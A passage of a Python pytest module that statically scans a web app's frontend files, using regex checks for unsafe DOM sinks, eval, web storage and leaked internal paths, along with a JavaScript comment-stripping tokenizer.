# Copyright 2026 Eri Santos (https://www.linkedin.com/in/eri-santos-mba-pmp-71a24b14/)
# SPDX-License-Identifier: Apache-2.0
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
"""Automated static security scan, WCAG 2.1 AA contrast, CSP, PWA precache, and RGBA icon suite."""

from __future__ import annotations

import gc
import json
import re
import struct
import time
import unicodedata
import zlib
from html.parser import HTMLParser
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from stride.clock import FixedClock
from stride.config import AppConfig
from stride.main import DEFAULT_STATIC_DIR, create_app
from stride.storage.base import StrideRepository

PNG_SIGNATURE: bytes = b"\x89PNG\r\n\x1a\n"
SCANNABLE_TEXT_SUFFIXES: frozenset[str] = frozenset({
    ".html",
    ".css",
    ".js",
    ".mjs",
    ".json",
    ".webmanifest",
    ".vtt",
})
ALLOWED_BINARY_SUFFIXES: frozenset[str] = frozenset({".png", ".mp4"})
EXPECTED_PRECACHE_COUNT: int = 33
EXPECTED_PNG_ICONS: tuple[tuple[str, int, int], ...] = (
    ("icon-192.png", 192, 192),
    ("icon-512.png", 512, 512),
    ("apple-touch-icon.png", 180, 180),
)
EXPECTED_MEDIA_POSTER_PNG: tuple[str, int, int] = (
    "stride-overview-poster.png",
    1080,
    1920,
)
MAX_MP4_BYTES: int = 5 * 1024 * 1024

HEX_COLOR_RE = re.compile(r"^#(?:[0-9a-fA-F]{3}|[0-9a-fA-F]{6})$")
CSS_COMMENT_RE = re.compile(r"/\*.*?\*/", re.DOTALL)
_CSS_STRING_OR_COMMENT_RE = re.compile(
    r"""('(?:\\.|[^'\\])*'|"(?:\\.|[^"\\])*")|/\*.*?\*/""",
    re.DOTALL,
)
CSS_VAR_DECL_RE = re.compile(r"(--[a-zA-Z0-9_-]+)\s*:\s*([^;]+);")


def _strip_css_comments(css_text: str) -> str:
    """Strips CSS `/* ... */` comments while preserving `'...'` and `"..."` string literals."""
    return _CSS_STRING_OR_COMMENT_RE.sub(lambda m: m.group(1) or "", css_text)
HTML_URL_ATTRS: frozenset[str] = frozenset({
    "href",
    "src",
    "srcset",
    "imagesrcset",
    "action",
    "formaction",
    "xlink:href",
    "data",
    "poster",
    "background",
    "ping",
})

# Boundary needles assembled from fragments so repository hygiene scans stay clean.
FORBIDDEN_BOUNDARY_NEEDLES: tuple[tuple[str, str, bool], ...] = (
    ("corp_email_leak", "@" + "google" + ".com", True),
    ("file_scheme_leak", "file:" + "//", True),
    ("overlay_path_leak", "battle" + "-" + "overlays", False),
    ("jetski_path_leak", "/." + "gemini/" + "jetski/", False),
    ("workstation_path_leak", "/" + "usr/local/" + "google/", False),
)

_SINK_INNER = "inner" + "HTML"
_SINK_OUTER = "outer" + "HTML"
_SINK_ADJACENT = "insertAdjacent" + "HTML"
_SINK_REACT = "dangerouslySet" + "InnerHTML"
_STORE_LOCAL = "local" + "Storage"
_STORE_SESSION = "session" + "Storage"
_INDEXED_TARGET = (
    r"[\w$\u0300-\u036f\u200c\u200d)\]](?<!\bof)(?<!\bin)(?<!\breturn)(?<!\bthrow)(?<!\bcase)"
)
_GLOBAL_WIN = r"(?:window|globalThis|self|top|parent|frames(?:\s*\[\s*\d+\s*\])?)"

JS_RAW_AND_CODE_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    (
        "unsafe_html_sink",
        re.compile(
            rf"\b(?:{_SINK_INNER}|{_SINK_OUTER}|{_SINK_ADJACENT}|{_SINK_REACT})\b"
        ),
    ),
)

_DESTRUCT_PRE = r"(?:[^{};]|\{[^{};]*\}|\{)*"
_DESTRUCT_POST = r"(?:[^{};]|\{[^{};]*\}|\})*"
_DESTRUCT_TAIL = r"(?:\s*(?:,\s*[^{};=()]*)*[\]\}])*\s*(?:=(?!=)|\bof\b|\bin\b|\)\s*(?:\{|=>))"


def _destruct_key(names_re: str) -> str:
    return (
        rf"(?:\[\s*['\"`]\s*(?:{names_re})\s*['\"`]\s*\]\s*:"
        rf"|(?<!['\"`])\b(?:{names_re})\b(?!['\"`])(?!\s*:\s*(?:['\"`0-9]|true\b|false\b|null\b)))"
    )


JS_CODE_ONLY_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    (
        "unsafe_html_sink_bracket_evasion",
        re.compile(
            r"""(?:\?\.\s*)?\[\s*['"`](?:inner|outer|insertAdjacent)['"`]\s*\+\s*['"`]HTML['"`]\s*\]"""
            rf"""|{_INDEXED_TARGET}\s*(?:\?\.\s*)?\[\s*\[\s*(?:['"`][^'"`]+['"`]\s*,\s*)+['"`][^'"`]+['"`]\s*\]\s*\.\s*join\s*\(\s*['"`]['"`]\s*\)"""
        ),
    ),
    (
        "unsafe_document_write",
        re.compile(
            r"""(?:\bdocument\b|(?:\?\.\s*)?\[\s*['"`]document['"`]\s*\])\s*"""
            r"""(?:(?:\.\s*|\?\.\s*)write(?:ln)?\b"""
            r"""|(?:\?\.\s*)?\[\s*['"`]write(?:ln)?['"`]\s*\]"""
            r"""|(?:\?\.\s*)?\[\s*['"`]write['"`]\s*\+)"""
            rf"""|\{{{_DESTRUCT_PRE}{_destruct_key("write|writeln")}{_DESTRUCT_POST}\}}{_DESTRUCT_TAIL}"""
            rf"""|\bReflect\s*\.\s*get\s*\(\s*(?:{_GLOBAL_WIN}\s*(?:\.\s*|\?\.\s*))?document\s*,\s*['"`]write(?:ln)?['"`]"""
        ),
    ),
    (
        "unsafe_contextual_fragment_or_domparser",
        re.compile(
            r"""\bcreateContextualFragment\b"""
            r"""|(?:\?\.\s*)?\[\s*['"`]createContextualFragment['"`]\s*\]"""
            r"""|\bDOMParser\b"""
            r"""|(?:\?\.\s*)?\[\s*['"`]DOMParser['"`]\s*\]"""
        ),
    ),
    (
        "unsafe_dynamic_eval",
        re.compile(
            r"""(?<![\w$.])\beval\b"""
            r"""|(?:\?\.\s*)?\[\s*['"`](?:eval|Function)['"`]\s*\]"""
            r"""|(?<![\w$.])\bFunction\s*\("""
            r"""|\bnew\s+Function\b"""
            rf"""|\b{_GLOBAL_WIN}\s*(?:\.\s*|\?\.\s*)(?:eval|Function)\b"""
            r"""|(?:\.\s*|\?\.\s*)constructor\b"""
            r"""|(?:\?\.\s*)?\[\s*['"`]constructor['"`]\s*\]"""
            r"""|\(\s*\d+\s*,\s*Function\s*\)"""
            r"""|\b(?:const|let|var)\s+[\w$]+\s*=\s*Function\b"""
            rf"""|\{{{_DESTRUCT_PRE}{_destruct_key("eval|Function|constructor")}{_DESTRUCT_POST}\}}{_DESTRUCT_TAIL}"""
            rf"""|\bReflect\s*\.\s*get\s*\(\s*[^,]+,\s*['"`](?:eval|Function|constructor)['"`]"""
            r"""|\b(?:setTimeout|setInterval)\s*\(\s*['"`]"""
            r"""|(?<![\w$.])\bimport\s*\(\s*['"`]\s*(?:(?i:https?:|data:|blob:|javascript:|vbscript:|file:)|//)"""
        ),
    ),
    (
        "forbidden_web_storage",
        re.compile(
            rf"""\b(?:{_STORE_LOCAL}|{_STORE_SESSION})\b"""
            rf"""|(?:\?\.\s*)?\[\s*['"`](?:{_STORE_LOCAL}|{_STORE_SESSION})['"`]\s*\]"""
            r"""|(?:\?\.\s*)?\[\s*['"`](?:local|session)['"`]\s*\+\s*['"`]Storage['"`]\s*\]"""
            rf"""|\{{{_DESTRUCT_PRE}{_destruct_key(f"{_STORE_LOCAL}|{_STORE_SESSION}")}{_DESTRUCT_POST}\}}{_DESTRUCT_TAIL}"""
        ),
    ),
    (
        "forbidden_native_dialog",
        re.compile(
            r"""(?<![\w$.])(?:alert|confirm|prompt)\s*\("""
            rf"""|\b{_GLOBAL_WIN}\s*(?:\.\s*|\?\.\s*)(?:alert|confirm|prompt)\b"""
            rf"""|{_INDEXED_TARGET}\s*(?:\?\.\s*)?\[\s*['"`](?:alert|confirm|prompt)['"`]\s*\]"""
            rf"""|\b{_GLOBAL_WIN}\s*(?:\?\.\s*)?\[\s*['"`](?:al|con|pro)['"`]\s*\+\s*['"`](?:ert|firm|mpt)['"`]\s*\]"""
            rf"""|\{{{_DESTRUCT_PRE}{_destruct_key("alert|confirm|prompt")}{_DESTRUCT_POST}\}}{_DESTRUCT_TAIL}"""
            rf"""|\bReflect\s*\.\s*get\s*\(\s*{_GLOBAL_WIN}\s*,\s*['"`](?:alert|confirm|prompt)['"`]"""
        ),
    ),
    (
        "forbidden_inline_style_mutation",
        re.compile(
            r"""(?:\.\s*|\?\.\s*)style\b"""
            rf"""|{_INDEXED_TARGET}\s*(?:\?\.\s*)?\[\s*['"`]\s*style\s*['"`]\s*\]"""
            rf"""|\{{{_DESTRUCT_PRE}{_destruct_key("style")}{_DESTRUCT_POST}\}}{_DESTRUCT_TAIL}"""
            r"""|(?:\.\s*|\?\.\s*)cssText\b"""
            r"""|(?:\?\.\s*)?\[\s*['"`]\s*cssText\s*['"`]\s*\]"""
            r"""|\bReflect\s*\.\s*(?:get|set)\s*\([^,]+,\s*['"`]\s*style\s*['"`]"""
            r"""|\bsetAttribute(?:NS)?\s*\(\s*(?:[^,]+,\s*)?['"`]\s*style\s*['"`]""",
            re.IGNORECASE,
        ),
    ),
    (
        "forbidden_inline_event_attr_mutation",
        re.compile(
            r"""\bsetAttribute(?:NS)?\s*\(\s*(?:[^,]+,\s*)?['"`]\s*on[a-z]+\s*['"`]""",
            re.IGNORECASE,
        ),
    ),
    (
        "forbidden_srcdoc_mutation",
        re.compile(
            r"""(?:\.\s*|\?\.\s*)srcdoc\b"""
            rf"""|{_INDEXED_TARGET}\s*(?:\?\.\s*)?\[\s*['"`]\s*srcdoc\s*['"`]\s*\]"""
            rf"""|\{{{_DESTRUCT_PRE}{_destruct_key("srcdoc")}{_DESTRUCT_POST}\}}{_DESTRUCT_TAIL}"""
            r"""|\bReflect\s*\.\s*(?:get|set)\s*\([^,]+,\s*['"`]\s*srcdoc\s*['"`]"""
            r"""|\bsetAttribute(?:NS)?\s*\(\s*(?:[^,]+,\s*)?['"`]\s*srcdoc\s*['"`]""",
            re.IGNORECASE,
        ),
    ),
    (
        "forbidden_ios_vibrate",
        re.compile(
            r"""\bnavigator\s*(?:\.\s*|\?\.\s*)vibrate\b"""
            r"""|\bnavigator\s*(?:\?\.\s*)?\[\s*['"`]vibrate['"`]\s*\]"""
        ),
    ),
)

JS_CODE_NO_STRINGS_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    (
        "unsafe_dynamic_eval",
        re.compile(r"""(?<![\w$.])\bFunction\b"""),
    ),
    (
        "forbidden_native_dialog",
        re.compile(r"""(?<![\w$.])\b(?:alert|confirm|prompt)\b(?!\s*:)"""),
    ),
    (
        "forbidden_inline_style_mutation",
        re.compile(
            rf"""\{{{_DESTRUCT_PRE}\bstyle\b(?!\s*:\s*(?:['"`0-9]|true\b|false\b|null\b)){_DESTRUCT_POST}\}}{_DESTRUCT_TAIL}""",
            re.IGNORECASE,
        ),
    ),
)

_JS_LINE_TERMINATORS: frozenset[str] = frozenset("\n\r\u2028\u2029")
_JS_WHITESPACE_CHARS: str = (
    " \t\r\n\f\v\u00a0\ufeff\u2028\u2029"
    "\u1680\u2000\u2001\u2002\u2003\u2004\u2005\u2006\u2007\u2008\u2009\u200a\u202f\u205f\u3000"
)
_JS_WHITESPACE_SET: frozenset[str] = frozenset(_JS_WHITESPACE_CHARS)

_JS_REGEX_PRECEDING_KEYWORDS: frozenset[str] = frozenset({
    "return",
    "throw",
    "case",
    "default",
    "delete",
    "void",
    "typeof",
    "yield",
    "await",
    "in",
    "instanceof",
    "of",
    "new",
    "else",
    "do",
    "break",
    "continue",
    "debugger",
})
_JS_COND_HEADER_KEYWORDS: frozenset[str] = frozenset({"if", "while", "for", "with"})
_JS_OBJ_LITERAL_KEYWORDS: frozenset[str] = frozenset({
    "return",
    "throw",
    "case",
    "default",
    "delete",
    "void",
    "typeof",
    "yield",
    "await",
    "in",
    "instanceof",
    "of",
    "new",
})
_JS_OBJ_LITERAL_PUNCT: frozenset[str] = frozenset({
    "=",
    "(",
    "[",
    ",",
    ":",
    "?",
    "??",
    "??=",
    "...",
    "+",
    "-",
    "*",
    "/",
    "%",
    "<",
    ">",
    "&",
    "|",
    "^",
    "~",
    "!",
})
_JS_OBJ_LITERAL_PRECEDERS: frozenset[str] = (
    _JS_OBJ_LITERAL_KEYWORDS | _JS_OBJ_LITERAL_PUNCT
)
_JS_REGEX_PRECEDING_PUNCT: frozenset[str] = frozenset("=([{,;:?!&|^~+-*%<>/")
_JS_PAREN_UNWRAP_PRECEDERS: frozenset[str] = (
    _JS_REGEX_PRECEDING_PUNCT
    | (_JS_REGEX_PRECEDING_KEYWORDS - {"new"})
    | frozenset({"=>", "...", "??", "??=", "LABEL_COLON"})
)
_JS_IDENT_HEX_DIGITS: frozenset[str] = frozenset("0123456789abcdefABCDEF")

WCAG_SURFACE_TOKENS: tuple[str, ...] = (
    "--bg-canvas",
    "--bg-surface",
    "--bg-elevated",
    "--bg-subtle",
    "--bg-hover",
)
WCAG_TEXT_TOKENS: tuple[str, ...] = (
    "--text-primary",
    "--text-secondary",
    "--text-muted",
    "--cat-work-text",
    "--cat-house-text",
    "--cat-self-text",
    "--cat-other-text",
    "--cat-plum-text",
    "--cat-teal-text",
    "--status-success-text",
    "--status-warning-text",
    "--status-danger-text",
    "--status-info-text",
)
WCAG_EXPLICIT_BADGE_PAIRS: tuple[tuple[str, str], ...] = (
    ("--accent-ink-fg", "--accent-ink"),
    ("--cat-work-text", "--cat-work-soft"),
    ("--cat-work-badge-fg", "--cat-work-badge-bg"),
    ("--cat-house-text", "--cat-house-soft"),
    ("--cat-house-badge-fg", "--cat-house-badge-bg"),
    ("--cat-self-text", "--cat-self-soft"),
    ("--cat-self-badge-fg", "--cat-self-badge-bg"),
    ("--cat-other-text", "--cat-other-soft"),
    ("--cat-other-badge-fg", "--cat-other-badge-bg"),
    ("--cat-plum-text", "--cat-plum-soft"),
    ("--cat-plum-badge-fg", "--cat-plum-badge-bg"),
    ("--cat-teal-text", "--cat-teal-soft"),
    ("--cat-teal-badge-fg", "--cat-teal-badge-bg"),
    ("--status-success-text", "--status-success-bg"),
    ("--status-warning-text", "--status-warning-bg"),
    ("--status-danger-text", "--status-danger-bg"),
    ("--status-danger-solid-fg", "--status-danger-solid"),
    ("--status-info-text", "--status-info-bg"),
)
WCAG_UI_CONTROL_TOKENS: tuple[str, ...] = ("--border-control", "--focus-ring")
WCAG_UI_CONTROL_SURFACES: tuple[str, ...] = (
    "--bg-canvas",
    "--bg-surface",
    "--bg-elevated",
)


def _match_js_unicode_ident_escape(source: str, pos: int) -> tuple[str, int] | None:
    r"""Matches ECMA-262 §12.7 `\uXXXX` or `\u{...}` (including leading zeros) inside a JS identifier."""
    n = len(source)
    if pos + 1 >= n or source[pos] != "\\" or source[pos + 1] != "u":
        return None
    if pos + 2 < n and source[pos + 2] == "{":
        end_b = source.find("}", pos + 3)
        if end_b != -1:
            hex_u = source[pos + 3 : end_b]
            if len(hex_u) >= 1 and all(c in _JS_IDENT_HEX_DIGITS for c in hex_u):
                cp = int(hex_u, 16)
                if 0 <= cp <= 0x10FFFF:
                    return chr(cp), end_b + 1
        return None
    if pos + 5 < n:
        hex4 = source[pos + 2 : pos + 6]
        if all(c in _JS_IDENT_HEX_DIGITS for c in hex4):
            return chr(int(hex4, 16)), pos + 6
    return None


_JS_WS_RUN_RE = re.compile(f"[{re.escape(_JS_WHITESPACE_CHARS)}]+")
_JS_ASCII_IDENT_RE = re.compile(r"[a-zA-Z_$][a-zA-Z0-9_$]*")
_JS_UNICODE_ID_CONTINUE_CATS: frozenset[str] = frozenset({"Mn", "Mc", "Nd", "Pc", "Nl"})


def _is_js_ident_start_char(ch: str) -> bool:
    return ch.isalpha() or ch in ("_", "$") or (
        not ch.isascii() and unicodedata.category(ch) == "Nl"
    )


def _is_js_ident_continue_char(ch: str) -> bool:
    return (
        ch.isalnum()
        or ch in ("_", "$", "\u200c", "\u200d")
        or (not ch.isascii() and unicodedata.category(ch) in _JS_UNICODE_ID_CONTINUE_CATS)
    )


def _consume_js_identifier(source: str, start: int) -> tuple[str, int] | None:
    r"""Consumes a JS identifier (ASCII, Unicode, `\uXXXX`, `\u{...}`) and returns `(decoded, next_i)`."""
    n = len(source)
    if start >= n:
        return None
    ascii_m = _JS_ASCII_IDENT_RE.match(source, start)
    if ascii_m is not None:
        end_pos = ascii_m.end()
        if end_pos >= n or (source[end_pos].isascii() and source[end_pos] != "\\"):
            return ascii_m.group(0), end_pos
    elif not _is_js_ident_start_char(source[start]) and (
        _match_js_unicode_ident_escape(source, start) is None
    ):
        return None

    chars: list[str] = []
    i = start
    while i < n:
        ch = source[i]
        if _is_js_ident_continue_char(ch):
            chars.append(ch)
            i += 1
        elif ch == "\\":
            esc = _match_js_unicode_ident_escape(source, i)
            if esc is None:
                break
            decoded_ch, next_i = esc
            chars.append(decoded_ch)
            i = next_i
        else:
            break
    return ("".join(chars), i) if chars else None


def _find_template_expr_end(source: str, start: int) -> int:
    """Finds the matching `}` index for a `${...}` expression (or `len(source)` at EOF)."""
    n = len(source)
    i = start
    brace_depth = 1
    can_start_regex = True
    prev_tok = ""
    prev_kw = ""
    pending_cond_paren = False
    saw_line_term = False
    ternary_depth = 0
    container_stack: list[tuple[str, bool, int]] = []

    while i < n and brace_depth > 0:
        ec = source[i]
        if ec in _JS_WHITESPACE_SET:
            if ec in _JS_LINE_TERMINATORS:
                saw_line_term = True
            i += 1
            continue
        line_term_before = saw_line_term
        saw_line_term = False

        if ec in ("'", '"'):
            quote = ec
            i += 1
            while i < n:
                sc = source[i]
                i += 1
                if sc == "\\" and i < n:
                    i += 1
                elif sc == quote:
                    break
            can_start_regex = prev_kw in ("import", "from")
            prev_tok = quote
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec == "`":
            i += 1
            while i < n:
                tc = source[i]
                if tc == "\\" and i + 1 < n:
                    i += 2
                elif tc == "`":
                    i += 1
                    break
                elif tc == "$" and i + 1 < n and source[i + 1] == "{":
                    nested_end = _find_template_expr_end(source, i + 2)
                    i = nested_end + 1 if nested_end < n else nested_end
                else:
                    i += 1
            can_start_regex = False
            prev_tok = "`"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec == "/":
            nxt = source[i + 1] if i + 1 < n else ""
            if nxt == "/":
                i += 2
                while i < n and source[i] not in _JS_LINE_TERMINATORS:
                    i += 1
                saw_line_term = line_term_before or (i < n)
                continue
            if nxt == "*":
                i += 2
                has_lt = line_term_before
                while i + 1 < n and not (source[i] == "*" and source[i + 1] == "/"):
                    if source[i] in _JS_LINE_TERMINATORS:
                        has_lt = True
                    i += 1
                i = min(n, i + 2)
                saw_line_term = has_lt
                continue
            if can_start_regex:
                i += 1
                in_class = False
                while i < n:
                    rc = source[i]
                    if rc in _JS_LINE_TERMINATORS:
                        break
                    i += 1
                    if rc == "\\" and i < n and source[i] not in _JS_LINE_TERMINATORS:
                        i += 1
                    elif rc == "[":
                        in_class = True
                    elif rc == "]":
                        in_class = False
                    elif rc == "/" and not in_class:
                        while i < n and (_is_js_ident_continue_char(source[i])):
                            i += 1
                        break
                can_start_regex = False
                prev_tok = "REGEX"
                prev_kw = ""
                pending_cond_paren = False
                continue
            i += 1
            can_start_regex = True
            prev_tok = "/"
            prev_kw = ""
            pending_cond_paren = False
            continue
        ident_match = _consume_js_identifier(source, i)
        if ident_match is not None:
            word, next_i = ident_match
            i = next_i
            is_prop = prev_tok in (".", "?.", "#")
            if is_prop:
                can_start_regex = False
                pending_cond_paren = False
                prev_kw = ""
                prev_tok = "IDENT"
            elif prev_kw in ("break", "continue") and not line_term_before:
                can_start_regex = True
                pending_cond_paren = False
                prev_kw = ""
                prev_tok = "IDENT"
            else:
                pending_cond_paren = (word in _JS_COND_HEADER_KEYWORDS) or (
                    prev_kw == "for" and word == "await"
                )
                can_start_regex = word in _JS_REGEX_PRECEDING_KEYWORDS
                prev_kw = word
                prev_tok = word if word in _JS_OBJ_LITERAL_KEYWORDS else "IDENT"
            continue
        if ec.isdigit():
            i += 1
            while i < n and (source[i].isalnum() or source[i] in (".", "_")):
                i += 1
            can_start_regex = False
            prev_tok = "0"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec == "." and i + 2 < n and source[i + 1] == "." and source[i + 2] == ".":
            i += 3
            can_start_regex = True
            prev_tok = "..."
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec == "?" and i + 1 < n and source[i + 1] == "?":
            if i + 2 < n and source[i + 2] == "=":
                i += 3
                prev_tok = "??="
            else:
                i += 2
                prev_tok = "??"
            can_start_regex = True
            prev_kw = ""
            pending_cond_paren = False
            continue
        if (
            ec == "?"
            and i + 1 < n
            and source[i + 1] == "."
            and not (i + 2 < n and source[i + 2].isdigit())
        ):
            i += 2
            can_start_regex = False
            prev_tok = "?."
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec == "?":
            i += 1
            ternary_depth += 1
            can_start_regex = True
            prev_tok = "?"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec == ":":
            i += 1
            if ternary_depth > 0:
                ternary_depth -= 1
                prev_tok = ":"
            elif (
                container_stack
                and container_stack[-1][0] == "{"
                and not container_stack[-1][1]
            ):
                prev_tok = ":"
            else:
                prev_tok = "LABEL_COLON"
            can_start_regex = True
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec == "=" and i + 1 < n and source[i + 1] == ">":
            i += 2
            can_start_regex = True
            prev_tok = "=>"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec in ("+", "-") and i + 1 < n and source[i + 1] == ec:
            i += 2
            can_start_regex = can_start_regex or line_term_before
            prev_tok = ec * 2
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec == "(":
            container_stack.append(("(", pending_cond_paren, ternary_depth))
            ternary_depth = 0
            i += 1
            can_start_regex = True
            prev_tok = "("
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec == ")":
            if container_stack and container_stack[-1][0] == "(":
                _, closes_cond, ternary_depth = container_stack.pop()
            else:
                closes_cond = False
            i += 1
            can_start_regex = closes_cond
            prev_tok = ")"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec == "[":
            container_stack.append(("[", False, ternary_depth))
            ternary_depth = 0
            i += 1
            can_start_regex = True
            prev_tok = "["
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec == "]":
            if container_stack and container_stack[-1][0] == "[":
                _, _, ternary_depth = container_stack.pop()
            i += 1
            can_start_regex = False
            prev_tok = "]"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec == "{":
            brace_depth += 1
            is_block = prev_tok not in _JS_OBJ_LITERAL_PRECEDERS
            container_stack.append(("{", is_block, ternary_depth))
            ternary_depth = 0
            i += 1
            can_start_regex = True
            prev_tok = "{"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ec == "}":
            brace_depth -= 1
            if brace_depth == 0:
                return i
            if container_stack and container_stack[-1][0] == "{":
                _, closes_block, ternary_depth = container_stack.pop()
            else:
                closes_block = True
            i += 1
            can_start_regex = closes_block
            prev_tok = "}"
            prev_kw = ""
            pending_cond_paren = False
            continue
        i += 1
        can_start_regex = ec in _JS_REGEX_PRECEDING_PUNCT
        prev_tok = ec
        prev_kw = ""
        pending_cond_paren = False

    return i


def strip_js_comments(source: str) -> str:
    """Strips JS `//`, `/* */`, and `#!` comments in `O(N)` time while preserving strings, templates, and RegExps."""
    out: list[str] = []
    n = len(source)
    i = 0
    can_start_regex = True
    prev_tok = ""
    prev_kw = ""
    pending_cond_paren = False
    saw_line_term = False
    ternary_depth = 0
    container_stack: list[tuple[str, bool, int]] = []
    ws_match = _JS_WS_RUN_RE.match
    ascii_ident_match = _JS_ASCII_IDENT_RE.match

    if n >= 2 and source[0] == "#" and source[1] == "!":
        i = 2
        while i < n and source[i] not in _JS_LINE_TERMINATORS:
            i += 1
        out.append(" ")

    while i < n:
        ch = source[i]
        if ch in _JS_WHITESPACE_SET:
            ws_m = ws_match(source, i)
            if ws_m is not None:
                ws_chunk = ws_m.group(0)
                if any(lt in ws_chunk for lt in _JS_LINE_TERMINATORS):
                    saw_line_term = True
                out.append(ws_chunk)
                i = ws_m.end()
            else:
                if ch in _JS_LINE_TERMINATORS:
                    saw_line_term = True
                out.append(ch)
                i += 1
            continue
        line_term_before = saw_line_term
        saw_line_term = False

        if ch in ("'", '"'):
            quote = ch
            out.append(ch)
            i += 1
            while i < n:
                c = source[i]
                out.append(c)
                i += 1
                if c == "\\" and i < n:
                    out.append(source[i])
                    i += 1
                elif c == quote:
                    break
            can_start_regex = prev_kw in ("import", "from")
            prev_tok = quote
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "`":
            out.append(ch)
            i += 1
            while i < n:
                c = source[i]
                if c == "\\" and i + 1 < n:
                    out.append(c)
                    out.append(source[i + 1])
                    i += 2
                elif c == "`":
                    out.append(c)
                    i += 1
                    break
                elif c == "$" and i + 1 < n and source[i + 1] == "{":
                    out.append("${")
                    expr_start = i + 2
                    expr_end = _find_template_expr_end(source, expr_start)
                    out.append(strip_js_comments(source[expr_start:expr_end]))
                    if expr_end < n and source[expr_end] == "}":
                        out.append("}")
                        i = expr_end + 1
                    else:
                        i = expr_end
                else:
                    out.append(c)
                    i += 1
            can_start_regex = False
            prev_tok = "`"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "/":
            nxt = source[i + 1] if i + 1 < n else ""
            if nxt == "/":
                i += 2
                while i < n and source[i] not in _JS_LINE_TERMINATORS:
                    i += 1
                out.append(" ")
                saw_line_term = line_term_before
                continue
            if nxt == "*":
                i += 2
                has_newline = False
                while i + 1 < n and not (source[i] == "*" and source[i + 1] == "/"):
                    if source[i] in _JS_LINE_TERMINATORS:
                        has_newline = True
                    i += 1
                i = min(n, i + 2)
                out.append("\n" if has_newline else " ")
                saw_line_term = line_term_before or has_newline
                continue
            if can_start_regex:
                out.append(ch)
                i += 1
                in_class = False
                while i < n:
                    rc = source[i]
                    if rc in _JS_LINE_TERMINATORS:
                        break
                    out.append(rc)
                    i += 1
                    if rc == "\\" and i < n and source[i] not in _JS_LINE_TERMINATORS:
                        out.append(source[i])
                        i += 1
                    elif rc == "[":
                        in_class = True
                    elif rc == "]":
                        in_class = False
                    elif rc == "/" and not in_class:
                        while i < n and _is_js_ident_continue_char(source[i]):
                            out.append(source[i])
                            i += 1
                        break
                can_start_regex = False
                prev_tok = "REGEX"
                prev_kw = ""
                pending_cond_paren = False
                continue
            out.append(ch)
            i += 1
            can_start_regex = True
            prev_tok = "/"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch.isascii() and (ch.isalpha() or ch in ("_", "$")):
            fast_m = ascii_ident_match(source, i)
            if fast_m is not None:
                end_p = fast_m.end()
                if end_p >= n or (source[end_p].isascii() and source[end_p] != "\\"):
                    ident_match: tuple[str, int] | None = (fast_m.group(0), end_p)
                else:
                    ident_match = _consume_js_identifier(source, i)
            else:
                ident_match = None
        elif ch == "\\" or not ch.isascii():
            ident_match = _consume_js_identifier(source, i)
        else:
            ident_match = None
        if ident_match is not None:
            word, next_i = ident_match
            out.append(source[i:next_i])
            i = next_i
            is_prop = prev_tok in (".", "?.", "#")
            if is_prop:
                can_start_regex = False
                pending_cond_paren = False
                prev_kw = ""
                prev_tok = "IDENT"
            elif prev_kw in ("break", "continue") and not line_term_before:
                can_start_regex = True
                pending_cond_paren = False
                prev_kw = ""
                prev_tok = "IDENT"
            else:
                pending_cond_paren = (word in _JS_COND_HEADER_KEYWORDS) or (
                    prev_kw == "for" and word == "await"
                )
                can_start_regex = word in _JS_REGEX_PRECEDING_KEYWORDS
                prev_kw = word
                prev_tok = word if word in _JS_OBJ_LITERAL_KEYWORDS else "IDENT"
            continue
        if ch.isdigit():
            out.append(ch)
            i += 1
            while i < n and (source[i].isalnum() or source[i] in (".", "_")):
                out.append(source[i])
                i += 1
            can_start_regex = False
            prev_tok = "0"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "." and i + 2 < n and source[i + 1] == "." and source[i + 2] == ".":
            out.append("...")
            i += 3
            can_start_regex = True
            prev_tok = "..."
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "?" and i + 1 < n and source[i + 1] == "?":
            if i + 2 < n and source[i + 2] == "=":
                out.append("??=")
                i += 3
                prev_tok = "??="
            else:
                out.append("??")
                i += 2
                prev_tok = "??"
            can_start_regex = True
            prev_kw = ""
            pending_cond_paren = False
            continue
        if (
            ch == "?"
            and i + 1 < n
            and source[i + 1] == "."
            and not (i + 2 < n and source[i + 2].isdigit())
        ):
            out.append("?.")
            i += 2
            can_start_regex = False
            prev_tok = "?."
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "?":
            out.append("?")
            i += 1
            ternary_depth += 1
            can_start_regex = True
            prev_tok = "?"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == ":":
            out.append(":")
            i += 1
            if ternary_depth > 0:
                ternary_depth -= 1
                prev_tok = ":"
            elif (
                container_stack
                and container_stack[-1][0] == "{"
                and not container_stack[-1][1]
            ):
                prev_tok = ":"
            else:
                prev_tok = "LABEL_COLON"
            can_start_regex = True
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "=" and i + 1 < n and source[i + 1] == ">":
            out.append("=>")
            i += 2
            can_start_regex = True
            prev_tok = "=>"
            prev_kw = ""
            pending_cond_paren = False
            continue
